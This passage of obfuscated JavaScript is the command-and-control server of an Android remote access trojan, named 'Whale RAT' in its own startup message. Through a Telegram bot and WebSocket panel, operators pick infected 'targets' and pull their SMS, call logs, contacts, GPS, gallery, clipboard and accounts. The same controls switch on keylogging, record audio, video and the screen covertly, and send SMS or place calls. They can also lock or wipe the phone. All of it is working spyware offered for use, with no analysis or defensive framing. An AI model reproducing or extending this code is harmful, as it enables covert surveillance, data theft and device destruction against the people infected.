          _0x5c97d0.device || _0x5c97d0.model || "Unknown Device";
        const _0x23242f = _0x5c97d0.battery;
        _0x33afbf.deviceId = _0x3bcae2;
        _0x33afbf.isPanel = false;
        const _0x42a086 = !devices.has(_0x3bcae2);
        const _0x1e510c = devices.get(_0x3bcae2);
        if (_0x1e510c && _0x1e510c.ws && _0x1e510c.ws !== _0x33afbf) {
          try {
            _0x1e510c.ws.terminate();
          } catch (_0xbb2d0f) {}
        }
        updateDevice(_0x3bcae2, {
          model: _0x244fde,
          ws: _0x33afbf,
          status: "Online",
          lastSeen: Date.now(),
          battery: _0x23242f,
        });
        console.log("[+] Device Online: " + _0x244fde + " (" + _0x3bcae2 + ")");
        if (_0x42a086) {
          bot
            .sendMessage(
              ADMIN_IDS[0],
              '<tg-emoji emoji-id="5429651785352501917">📶</tg-emoji> <b>New Device Online :</b> ' +
                escapeHTML(_0x244fde) +
                "\n<code>" +
                _0x3bcae2 +
                "</code>",
              {
                parse_mode: "HTML",
              },
            )
            .catch(() => {});
        }
        if (autoScreenshotOnConnect) {
          setTimeout(() => {
            if (
              sendCommand(_0x3bcae2, {
                action: "screenshot",
              })
            ) {
              console.log(
                "[AUTO] Screenshot requested for newly connected device: " +
                  _0x3bcae2,
              );
            }
          }, 3000);
        }
        wss.clients.forEach((_0x37b687) => {
          if (_0x37b687.isPanel && _0x37b687.readyState === webSocket.OPEN) {
            _0x37b687.send(
              JSON.stringify({
                event: "device_connected",
                id: _0x3bcae2,
                model: _0x244fde,
                battery: _0x23242f,
                isNew: _0x42a086,
              }),
            );
          }
        });
      } else if (
        _0x5c97d0.event === "camera_frame" ||
        _0x5c97d0.event === "screen_frame"
      ) {
        const _0x4cf95e = _0x5c97d0.id || _0x33afbf.deviceId;
        const _0xac92b4 = devices.get(_0x4cf95e);
        if (_0xac92b4) {
          _0xac92b4.lastSeen = Date.now();
          if (_0x5c97d0.event === "camera_frame") {
            _0xac92b4.latestCameraFrame = _0x5c97d0.data;
          } else {
            _0xac92b4.latestScreenFrame = _0x5c97d0.data;
          }
          const _0x9a892c = JSON.stringify({
            event: _0x5c97d0.event,
            id: _0x4cf95e,
            data: _0x5c97d0.data,
            ts: Date.now(),
          });
          wss.clients.forEach((_0x4bd057) => {
            if (
              _0x4bd057.isPanel &&
              _0x4bd057.targetUuid === _0x4cf95e &&
              _0x4bd057.readyState === webSocket.OPEN
            ) {
              _0x4bd057.send(_0x9a892c);
            }
          });
        }
      } else if (_0x5c97d0.event === "panel_init") {
        _0x33afbf.isPanel = true;
        _0x33afbf.targetUuid = _0x5c97d0.uuid;
        if (!activePanels.has(_0x5c97d0.uuid)) {
          activePanels.set(_0x5c97d0.uuid, new Set());
        }
        activePanels.get(_0x5c97d0.uuid).add(_0x33afbf);
        console.log("[Panel] Initialized for device: " + _0x5c97d0.uuid);
        const _0x199a79 = devices.get(_0x5c97d0.uuid);
        if (_0x199a79) {
          const _0x1d8b6c = getDeviceLogs(_0x5c97d0.uuid);
          _0x33afbf.send(
            JSON.stringify({
              event: "panel_data",
              id: _0x5c97d0.uuid,
              logs: _0x1d8b6c,
              smsList: _0x199a79.smsList || [],
              smsText: _0x199a79.lastSmsText || "",
              callsList: _0x199a79.callsList || [],
              callsText: _0x199a79.lastCallsText || "",
              contactsList: _0x199a79.contactsList || [],
              contactsText: _0x199a79.lastContactsText || "",
              clipboardData: _0x199a79.clipboardData || [],
              appsList: _0x199a79.appsList || [],
              deviceInfoList: _0x199a79.deviceInfoList || [],
            }),
          );
        }
      }
    } catch (_0x4d254d) {
      console.error("WS Error:", _0x4d254d.message);
    }
  });
  _0x33afbf.on("close", () => {
    if (_0x33afbf.isPanel && _0x33afbf.targetUuid) {
      const _0x1858e8 = activePanels.get(_0x33afbf.targetUuid);
      if (_0x1858e8) {
        _0x1858e8.delete(_0x33afbf);
      }
    }
    if (_0x33afbf.deviceId) {
      const _0x5b237e = devices.get(_0x33afbf.deviceId);
      if (_0x5b237e && _0x5b237e.ws === _0x33afbf) {
        _0x5b237e.status = "Offline";
        _0x5b237e.ws = null;
      }
    }
  });
});
const kbd = {
  keyboard: [
    [
      {
        text: "Devices",
        icon_custom_emoji_id: "5447410659077661506",
      },
      {
        text: "Commands",
        icon_custom_emoji_id: "5443038326535759644",
      },
    ],
    [
      {
        text: "Files",
        icon_custom_emoji_id: "5395444784611480792",
      },
    ],
    [
      {
        text: "Keylog ON",
        icon_custom_emoji_id: "5348125953090403204",
      },
      {
        text: "Keylog OFF",
        icon_custom_emoji_id: "5359543311897998264",
      },
    ],
  ],
  resize_keyboard: true,
};
const getControlButtons = (_0x1601b8) => {
  return {
    inline_keyboard: [
      [
        {
          text: "Calls",
          callback_data: "send:" + _0x1601b8 + ":calls",
          icon_custom_emoji_id: "5224736245665511429",
        },
        {
          text: "Contacts",
          callback_data: "send:" + _0x1601b8 + ":contacts",
          icon_custom_emoji_id: "5445221832074483553",
        },
      ],
      [
        {
          text: "SMS",
          callback_data: "send:" + _0x1601b8 + ":sms",
          icon_custom_emoji_id: "6093875388281263010",
        },
        {
          text: "GPS",
          callback_data: "send:" + _0x1601b8 + ":location",
          icon_custom_emoji_id: "5391032818111363540",
        },
      ],
      [
        {
          text: "Screenshot",
          callback_data: "send:" + _0x1601b8 + ":screenshot",
          icon_custom_emoji_id: "5229064374403998351",
        },
        {
          text: "Gallery",
          callback_data: "send:" + _0x1601b8 + ":gallery",
          icon_custom_emoji_id: "6129913342170506824",
        },
      ],
      [
        {
          text: "Keylog ON",
          callback_data: "send:" + _0x1601b8 + ":keylog_on",
          icon_custom_emoji_id: "5348125953090403204",
        },
        {
          text: "Keylog OFF",
          callback_data: "send:" + _0x1601b8 + ":keylog_off",
          icon_custom_emoji_id: "5359543311897998264",
        },
      ],
      [
        {
          text: "Cam",
          callback_data: "send:" + _0x1601b8 + ":camera_main",
          icon_custom_emoji_id: "6129879029676776924",
        },
        {
          text: "Selfie",
          callback_data: "send:" + _0x1601b8 + ":camera_selfie",
          icon_custom_emoji_id: "6129879029676776924",
        },
      ],
      [
        {
          text: "Clip",
          callback_data: "send:" + _0x1601b8 + ":clipboard",
          icon_custom_emoji_id: "5197269100878907942",
        },
        {
          text: "Call",
          callback_data: "call_prompt:" + _0x1601b8,
          icon_custom_emoji_id: "5224736245665511429",
        },
      ],
      [
        {
          text: "Vibrate",
          callback_data: "send:" + _0x1601b8 + ":vibrate",
          icon_custom_emoji_id: "5413879192267805083",
        },
        {
          text: "Accounts",
          callback_data: "send:" + _0x1601b8 + ":accounts",
          icon_custom_emoji_id: "5334544901428229844",
        },
      ],
      [
        {
          text: "Lock",
          callback_data: "send:" + _0x1601b8 + ":lock_now",
          icon_custom_emoji_id: "5296369303661067030",
        },
        {
          text: "Clear Notifs",
          callback_data: "send:" + _0x1601b8 + ":clear_notifs",
          icon_custom_emoji_id: "6129486856212979482",
        },
      ],
      [
        {
          text: "Stop Audio",
          callback_data: "send:" + _0x1601b8 + ":stop_audio_player",
          icon_custom_emoji_id: "5388632425314140043",
        },
        {
          text: "Send SMS",
          callback_data: "sms_prompt:" + _0x1601b8,
          icon_custom_emoji_id: "5253742260054409879",
        },
      ],
      [
        {
          text: "Rec Audio",
          callback_data: "audio_prompt:" + _0x1601b8,
          icon_custom_emoji_id: "5294339927318739359",
        },
        {
          text: "Rec Video",
          callback_data: "video_menu:" + _0x1601b8,
          icon_custom_emoji_id: "6129879029676776924",
        },
      ],
      [
        {
          text: "Screen Rec",
          callback_data: "screen_prompt:" + _0x1601b8,
          icon_custom_emoji_id: "5229064374403998351",
        },
        {
          text: "Stop Screen Rec",
          callback_data: "send:" + _0x1601b8 + ":stop_screen_record",
          icon_custom_emoji_id: "5388632425314140043",
        },
      ],
      [
        {
          text: "Screenrecords",
          callback_data: "screenrecords:" + _0x1601b8,
          icon_custom_emoji_id: "6129879029676776924",
        },
      ],
      [
        {
          text: "WIPE DATA",
          callback_data: "wipe_confirm:" + _0x1601b8,
          icon_custom_emoji_id: "5420323339723881652",
          style: "danger",
        },
      ],
    ],
  };
};
let isStarting = false;
bot.on("message", async (_0x5e07d6) => {
  try {
    const _0x434fe2 = _0x5e07d6.text;
    const _0x426d32 = _0x5e07d6.chat.id.toString();
    if (!_0x434fe2) {
      return;
    }
    if (!ADMIN_IDS.includes(_0x426d32)) {
      console.log(
        "[SEC] Unauthorized access attempt from Chat ID: " +
          _0x426d32 +
          " (" +
          (_0x5e07d6.from ? _0x5e07d6.from.username : "unknown") +
          ') - Message: "' +
          _0x434fe2 +
          '"',
      );
      if (_0x434fe2.startsWith("/")) {
        bot
          .sendMessage(
            _0x426d32,
            "⚠️ <b>Unauthorized Access</b>\nYour Chat ID (<code>" +
              _0x426d32 +
              "</code>) is not in the allowed list.",
            {
              parse_mode: "HTML",
            },
          )
          .catch(() => {});
      }
      return;
    }
    const _0x38df74 = _0x434fe2 === "/start";
    const _0x444f12 = _0x434fe2 === "/r";
    const _0x39a1c7 = /Refresh Bot/i.test(_0x434fe2);
    const _0x543395 = /Clear Logs/i.test(_0x434fe2);
    const _0x43705d = /Devices/i.test(_0x434fe2);
    const _0x4dddac = /Commands/i.test(_0x434fe2);
    const _0x1d789b = /Files/i.test(_0x434fe2);
    const _0x57a048 = /Keylog ON/i.test(_0x434fe2);
    const _0x336de3 = /Keylog OFF/i.test(_0x434fe2);
    const _0x259bc1 = _0x434fe2.startsWith("/name ");
    if (_0x259bc1) {
      const _0x4e2b55 = _0x434fe2.replace("/name ", "").trim().split(/\s+/);
      const _0x4267b3 = _0x4e2b55[0];
      const _0x3c242a = _0x4e2b55
        .slice(1)
        .join(" ")
        .replace(/['"]/g, "")
        .trim();
      if (!_0x4267b3 || !_0x3c242a) {
        return bot.sendMessage(
          _0x426d32,
          '<b>Usage:</b> <code>/name &lt;uuid&gt; "nickname"</code>',
          {
            parse_mode: "HTML",
          },
        );
      }
      setDeviceMeta(_0x4267b3, "nickname", _0x3c242a);
      const _0x3aa54b = devices.get(_0x4267b3);
      if (_0x3aa54b) {
        _0x3aa54b.nickname = _0x3c242a;
      }
      bot.sendMessage(
        _0x426d32,
        "✅ <b>Device renamed</b>\n<code>" +
          _0x4267b3.slice(0, 12) +
          "...</code> → <b>" +
          escapeHTML(_0x3c242a) +
          "</b>",
        {
          parse_mode: "HTML",
          reply_markup: kbd,
        },
      );
      return;
    }
    if (_0x38df74) {
      if (isStarting) {
        return;
      }
      isStarting = true;
      try {
        const _0x266496 = await bot.sendMessage(
          _0x426d32,
          '<tg-emoji emoji-id="5197371802136892976">🔨</tg-emoji> <b>Bot Server Has Been Starting</b>\n    <tg-emoji emoji-id="5197269100878907942">📋</tg-emoji> <b>Please wait Until System is refreshed</b>',
          {
            parse_mode: "HTML",
          },
        );
        setTimeout(async () => {
          try {
            await bot.deleteMessage(_0x426d32, _0x266496.message_id);
          } catch (_0x3aa131) {}
          try {
            await bot.sendPhoto(_0x426d32, BANNER_IMAGE, {
              caption:
                '<tg-emoji emoji-id="5201691993775818138">💚</tg-emoji> <b>Whale RAT Has Been Started</b>\n<tg-emoji emoji-id="5447410659077661506">🌐</tg-emoji> <b>Searching for connections</b>\n\n━━━━━━━━━━━━━━━━━━\n👨‍💻 <b>Developer:</b> <a href="https://github.com/zidhuxdev">ZidhuXD</a>\n📩 <b>Contact:</b> <a href="https://zidhuxd.com/contact">Get in Touch</a>\n━━━━━━━━━━━━━━━━━━',
              parse_mode: "HTML",
              reply_markup: kbd,
            });
          } catch (_0x15cd35) {
            console.error("Start error:", _0x15cd35.message);
          } finally {
            isStarting = false;
          }
        }, 2000);
      } catch (_0x29cf19) {
        isStarting = false;
        console.error("Bot start notification failed:", _0x29cf19.message);
      }
    } else if (_0x39a1c7) {
      isStarting = false;
      bot.sendMessage(_0x426d32, "🔄 <b>Bot State Refreshed</b>", {
        parse_mode: "HTML",
        reply_markup: kbd,
      });
    } else if (_0x543395) {
      devices.forEach((_0x48d050) => (_0x48d050.logs = []));
      clearAllLogs();
      bot.sendMessage(_0x426d32, "🧹 <b>All logs cleared (RAM + SQLite)</b>", {
        parse_mode: "HTML",
        reply_markup: kbd,
      });
    } else if (_0x444f12) {
      telegramState.clear();
      bot
        .sendMessage(
          _0x426d32,
          '<b><tg-emoji emoji-id="5197371802136892976">⭐</tg-emoji> System Reset Complete</b>\nAll logs and states have been cleared.',
          {
            parse_mode: "HTML",
          },
        )
        .then(() => {
          bot.emit(
            "message",
            Object.assign({}, _0x5e07d6, {
              text: "/start",
            }),
          );
        });
    } else if (_0x43705d) {
      const _0x30f8f7 = Array.from(devices.values());
      if (_0x30f8f7.length === 0) {
        return bot.sendMessage(
          _0x426d32,
          "❌ <b>No devices connected yet.</b> (PID: " +
            process.pid +
            ")\n\n<i>Waiting for a device to register...</i>",
          {
            parse_mode: "HTML",
          },
        );
      }
      let _0xdb97b1 =
        '<b><tg-emoji emoji-id="5447410659077661506">⭐</tg-emoji> Active Targets:</b> (PID: ' +
        process.pid +
        ")\n\n";
      _0x30f8f7.forEach((_0x14e37d) => {
        const _0x231341 =
          (_0x14e37d.ws && _0x14e37d.ws.readyState === webSocket.OPEN) ||
          Date.now() - (_0x14e37d.lastSeen || 0) < 60000;
        const _0x39a4a9 = _0x231341
          ? '<tg-emoji emoji-id="5429651785352501917">🟢</tg-emoji>'
          : '<tg-emoji emoji-id="5429518319243775957">🔴</tg-emoji>';
        _0xdb97b1 +=
          _0x39a4a9 +
          " <b>" +
          escapeHTML(_0x14e37d.model || "Unknown") +
          "</b>\n";
        _0xdb97b1 += "ID: <code>" + _0x14e37d.uuid + "</code>\n";
        const _0x19dc3c = new Date(_0x14e37d.lastSeen).toLocaleString("en-IN", {
          timeZone: "Asia/Kolkata",
          hour: "2-digit",
          minute: "2-digit",
          second: "2-digit",
          hour12: true,
        });
        _0xdb97b1 += "Last seen: " + _0x19dc3c + " (IST)\n";
        const _0x3bc2a4 =
          _0x14e37d.battery !== undefined && _0x14e37d.battery !== null
            ? _0x14e37d.battery + "%"
            : "Updating...";
        _0xdb97b1 +=
          '<tg-emoji emoji-id="6129801569941592173">🔴</tg-emoji> Battery: ' +
          _0x3bc2a4 +
          "\n";
        const _0x43dbbd = _0x14e37d.keylogEnabled ? "🟢 ON" : "🔴 OFF";
        _0xdb97b1 += "⌨️ Keylog: <b>" + _0x43dbbd + "</b>\n\n";
      });
      bot.sendMessage(_0x426d32, _0xdb97b1, {
        parse_mode: "HTML",
        reply_markup: kbd,
      });
    } else if (_0x4dddac || _0x1d789b) {
      const _0x34029c = Array.from(devices.values());
      if (_0x34029c.length === 0) {
        return bot.sendMessage(
          _0x426d32,
          '<tg-emoji emoji-id="5420323339723881652">⚠️</tg-emoji> <b>There is no connected Devices</b> (PID: ' +
            process.pid +
            ")",
          {
            parse_mode: "HTML",
          },
        );
      }
      const _0x55e702 = _0x1d789b ? "list_files" : "cmds";
      const _0x564c0b = _0x34029c.map((_0x393db8) => {
        const _0x9dfc21 =
          (_0x393db8.ws && _0x393db8.ws.readyState === webSocket.OPEN) ||
          Date.now() - (_0x393db8.lastSeen || 0) < 60000;
        const _0x195cb7 = _0x9dfc21
          ? "5429651785352501917"
          : "5429518319243775957";
        return [
          {
            text: _0x393db8.model || "Unknown",
            callback_data: _0x55e702 + ":" + _0x393db8.uuid,
            icon_custom_emoji_id: _0x195cb7,
          },
        ];
      });
      bot.sendMessage(
        _0x426d32,
        '<b><tg-emoji emoji-id="5395444784611480792">⭐</tg-emoji> Select Target:</b> (PID: ' +
          process.pid +
          ")",
        {
          parse_mode: "HTML",
          reply_markup: {
            inline_keyboard: _0x564c0b,
          },
        },
      );
    } else if (_0x57a048 || _0x336de3) {
      const _0x3784f9 = telegramState.get(_0x426d32);
      if (!_0x3784f9 || !_0x3784f9.uuid) {
        return bot.sendMessage(
          _0x426d32,
          "<b>⚠️ Please select a target device first from ⚠️ Commands</b>",
          {
            parse_mode: "HTML",
          },
        );
      }
      const _0x2fc610 = _0x57a048 ? "keylog_on" : "keylog_off";
      updateDevice(_0x3784f9.uuid, {
        keylogEnabled: _0x57a048,
      });
      if (
        sendCommand(_0x3784f9.uuid, {
          action: _0x2fc610,
        })
      ) {
        bot.sendMessage(
          _0x426d32,
          "✅ <b>Keylog " + (_0x57a048 ? "ON" : "OFF") + " Command Sent</b>",
          {
            parse_mode: "HTML",
            reply_markup: kbd,
          },
        );
      } else {
        bot.sendMessage(_0x426d32, "❌ <b>Target device is offline</b>", {
          parse_mode: "HTML",
          reply_markup: kbd,
        });
      }
    } else if (_0x5e07d6.reply_to_message) {
      const _0xdb5772 = _0x5e07d6.reply_to_message.text || "";
      const _0x566cb0 = telegramState.get(_0x426d32) || {};
      if (_0x566cb0.uuid) {
        lastRequestBy.set(_0x566cb0.uuid, _0x426d32);
      }
      if (_0xdb5772.includes("Enter path")) {
        sendCommand(_0x566cb0.uuid, {
          action: "files_list",
          path: _0x434fe2,
        });
        bot.sendMessage(_0x426d32, "✅ File List Request Sent", {
          reply_markup: kbd,
        });
      } else if (_0xdb5772.includes("Enter number")) {
        _0x566cb0.num = _0x434fe2;
        telegramState.set(_0x426d32, _0x566cb0);
        bot.sendMessage(_0x426d32, "<b>Enter Message:</b>", {
          reply_markup: {
            force_reply: true,
          },
          parse_mode: "HTML",
        });
      } else if (_0xdb5772.includes("Enter Message")) {
        sendCommand(_0x566cb0.uuid, {
          action: "send_sms",
          number: _0x566cb0.num,
          text: _0x434fe2,
        });
        bot.sendMessage(_0x426d32, "✅ SMS Command Sent", {
          reply_markup: kbd,
        });
      } else if (_0xdb5772.includes("Enter phone")) {
        sendCommand(_0x566cb0.uuid, {
          action: "make_call",
          number: _0x434fe2,
        });
        bot.sendMessage(_0x426d32, "✅ Call Command Sent", {
          reply_markup: kbd,
        });
      } else if (_0xdb5772.includes("Enter duration for audio")) {
        sendCommand(_0x566cb0.uuid, {
          action: "record_audio",
          duration: _0x434fe2,
        });
        bot.sendMessage(_0x426d32, "✅ Audio Recording Command Sent", {
          reply_markup: kbd,
        });
      } else if (_0xdb5772.includes("Enter duration for back video")) {
        sendCommand(_0x566cb0.uuid, {
          action: "record_video",
          duration: _0x434fe2,
          front: false,
        });
        bot.sendMessage(_0x426d32, "✅ Video Recording (Back) Command Sent", {
          reply_markup: kbd,
        });
      } else if (_0xdb5772.includes("Enter duration for front video")) {
        sendCommand(_0x566cb0.uuid, {
          action: "record_video",
          duration: _0x434fe2,
          front: true,
        });
        bot.sendMessage(_0x426d32, "✅ Video Recording (Front) Command Sent", {
          reply_markup: kbd,
        });
      } else if (_0xdb5772.includes("Enter duration for screen recording")) {
        sendCommand(_0x566cb0.uuid, {
          action: "start_screen_record",
          duration: _0x434fe2,
        });
        bot.sendMessage(
          _0x426d32,
          "✅ Screen Recording Command Sent (" + _0x434fe2 + "s)",
          {
            reply_markup: kbd,
          },
        );
      } else if (_0xdb5772.includes("ARE YOU SURE")) {
        if (_0x434fe2 === "CONFIRM WIPE") {
          sendCommand(_0x566cb0.uuid, {
            action: "wipe_data",
          });
          bot.sendMessage(_0x426d32, "✅ Wipe Command Sent");
        } else {
          bot.sendMessage(
            _0x426d32,
            "❌ Wipe Cancelled (Incorrect confirmation)",
          );
        }
      }
    }
  } catch (_0x52e1f9) {
    console.error("Bot Message Error:", _0x52e1f9.message);
  }
});
bot.on("callback_query", (_0x5c0088) => {
  try {
    const _0x43bf7a = _0x5c0088.data.split(":");
    const _0x48a86a = _0x43bf7a[0];
    const _0x2e59e0 = _0x43bf7a[1];
    const _0x1f3367 = _0x43bf7a[2];
    const _0x2f574d = _0x5c0088.message.chat.id.toString();
    if (!ADMIN_IDS.includes(_0x2f574d)) {
      return;
    }
    telegramState.set(_0x2f574d, {
      uuid: _0x2e59e0,
    });
    if (_0x2e59e0) {
      lastRequestBy.set(_0x2e59e0, _0x2f574d);
    }
    if (_0x48a86a === "cmds") {
      const _0x427d92 = devices.get(_0x2e59e0);
      const _0x426bfc =
        '<b><tg-emoji emoji-id="5341715473882955310">🕳️</tg-emoji> Control Panel: ' +
        escapeHTML(_0x427d92 ? _0x427d92.model : "Target") +
        "</b>";
      bot
        .sendMessage(_0x2f574d, _0x426bfc, {
          parse_mode: "HTML",
          reply_markup: getControlButtons(_0x2e59e0),
        })
        .then((_0x263c02) => {
          bot
            .pinChatMessage(_0x2f574d, _0x263c02.message_id, {
              disable_notification: true,
            })
            .catch(() => {});
          bot
            .deleteMessage(_0x2f574d, _0x5c0088.message.message_id)
            .catch(() => {});
        });
    } else if (_0x48a86a === "send") {
      const _0x26bc40 = devices.get(_0x2e59e0);
      if (_0x1f3367 === "keylog_on") {
        updateDevice(_0x2e59e0, {
          keylogEnabled: true,
        });
      } else if (_0x1f3367 === "keylog_off") {
        updateDevice(_0x2e59e0, {
          keylogEnabled: false,
        });
      }
      if (
        sendCommand(_0x2e59e0, {
          action: _0x1f3367,
        })
      ) {
        bot.answerCallbackQuery(_0x5c0088.id, {
          text: "Command Sent ✅",
        });
        const _0x2a067d = new Date().toLocaleString("en-IN", {
          timeZone: "Asia/Kolkata",
          hour: "2-digit",
          minute: "2-digit",
          hour12: true,
        });
        const _0x4de20f =
          '<b><tg-emoji emoji-id="5341715473882955310">🕳️</tg-emoji> Control Panel: ' +
          escapeHTML(_0x26bc40 ? _0x26bc40.model : "Target") +
          "</b>\n\n" +
          ("✅ Last: <code>" + _0x1f3367.toUpperCase() + "</code>\n") +
          ("🕒 Time: <code>" + _0x2a067d + " IST</code>");
        bot
          .sendMessage(_0x2f574d, _0x4de20f, {
            chat_id: _0x2f574d,
            parse_mode: "HTML",
            reply_markup: getControlButtons(_0x2e59e0),
          })
          .then((_0xfe8d5f) => {
            bot
              .pinChatMessage(_0x2f574d, _0xfe8d5f.message_id, {
                disable_notification: true,
              })
              .catch(() => {});
            bot
              .deleteMessage(_0x2f574d, _0x5c0088.message.message_id)
              .catch(() => {});
          });
      } else {
        bot.answerCallbackQuery(_0x5c0088.id, {
          text: "Failed: Device Offline ❌",
          show_alert: true,
        });
      }
    } else if (_0x48a86a === "call_prompt") {
      bot.sendMessage(_0x2f574d, "<b>Enter phone number:</b>", {
        reply_markup: {
          force_reply: true,
        },
        parse_mode: "HTML",
      });
    } else if (_0x48a86a === "sms_prompt") {
      bot.sendMessage(_0x2f574d, "<b>Enter number:</b>", {
        reply_markup: {
          force_reply: true,
        },
        parse_mode: "HTML",
      });
    } else if (_0x48a86a === "wipe_confirm") {
      bot.sendMessage(
        _0x2f574d,
        "<b>⚠️ ARE YOU SURE?</b>\nReply with <code>CONFIRM WIPE</code> to factory reset the device.",
        {
          reply_markup: {
            force_reply: true,
          },
          parse_mode: "HTML",
        },
      );
    } else if (_0x48a86a === "list_files") {
      sendCommand(_0x2e59e0, {
        action: "files_list",
        path: "/",
      });
      bot.sendMessage(_0x2f574d, "<b>Enter path (or reply with /):</b>", {
        reply_markup: {
          force_reply: true,
        },
        parse_mode: "HTML",
      });
    } else if (_0x48a86a === "audio_prompt") {
      bot.sendMessage(_0x2f574d, "<b>Enter duration for audio (seconds):</b>", {
        reply_markup: {
          force_reply: true,
        },
        parse_mode: "HTML",
      });
    } else if (_0x48a86a === "video_menu") {
      bot.sendMessage(_0x2f574d, "<b>📹 Select Camera for Recording:</b>", {
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "Back Camera",
                callback_data: "video_prompt_back:" + _0x2e59e0,
                icon_custom_emoji_id: "6129879029676776924",
              },
            ],
            [
              {
                text: "Front Camera",
                callback_data: "video_prompt_front:" + _0x2e59e0,
                icon_custom_emoji_id: "6129879029676776924",
              },
            ],
          ],
        },
      });
    } else if (_0x48a86a === "video_prompt_back") {
      bot.sendMessage(
        _0x2f574d,
        "<b>Enter duration for back video (seconds):</b>",
        {
          reply_markup: {
            force_reply: true,
          },
          parse_mode: "HTML",
        },
      );
    } else if (_0x48a86a === "video_prompt_front") {
      bot.sendMessage(
        _0x2f574d,
        "<b>Enter duration for front video (seconds):</b>",
        {
          reply_markup: {
            force_reply: true,
          },
          parse_mode: "HTML",
        },
      );
    } else if (_0x48a86a === "screen_prompt") {
      bot.sendMessage(
        _0x2f574d,
        "<b>Enter duration for screen recording (seconds):</b>",
        {
          reply_markup: {
            force_reply: true,
          },
          parse_mode: "HTML",
        },
      );
    } else if (_0x48a86a === "screenrecords") {
      const _0x11d2d6 = devices.get(_0x2e59e0);
      const _0x435276 =
        _0x11d2d6 && _0x11d2d6.screenRecordGallery
          ? _0x11d2d6.screenRecordGallery
          : [];
      if (_0x435276.length === 0) {
        bot.answerCallbackQuery(_0x5c0088.id, {
          text: "No screen records found 📭",
          show_alert: true,
        });
      } else {
        bot.answerCallbackQuery(_0x5c0088.id, {
          text: "Found " + _0x435276.length + " screen records",
        });
        let _0x489d69 =
          "<b>🎥 Screen Records for " +
          escapeHTML(_0x11d2d6 ? _0x11d2d6.model : "Target") +
          ":</b>\n\n";
        _0x435276.forEach((_0x1f9415, _0x1a34a5) => {
          const _0x54a6f9 = new Date(_0x1f9415.ts).toLocaleString();
          _0x489d69 +=
            _0x1a34a5 +
            1 +
            ". <code>" +
            escapeHTML(_0x1f9415.name) +
            "</code> (" +
            _0x54a6f9 +
            ')\n<a href="' +
            _0x1f9415.url +
            '">📥 Download Video</a>\n\n';
        });
        bot.sendMessage(_0x2f574d, _0x489d69, {
          parse_mode: "HTML",
          disable_web_page_preview: true,
        });
      }
    }
  } catch (_0x52cf27) {
    console.error("Callback Query Error:", _0x52cf27.message);
  }
});
server.listen(PORT, () => console.log("[SYS] Server online on " + PORT));
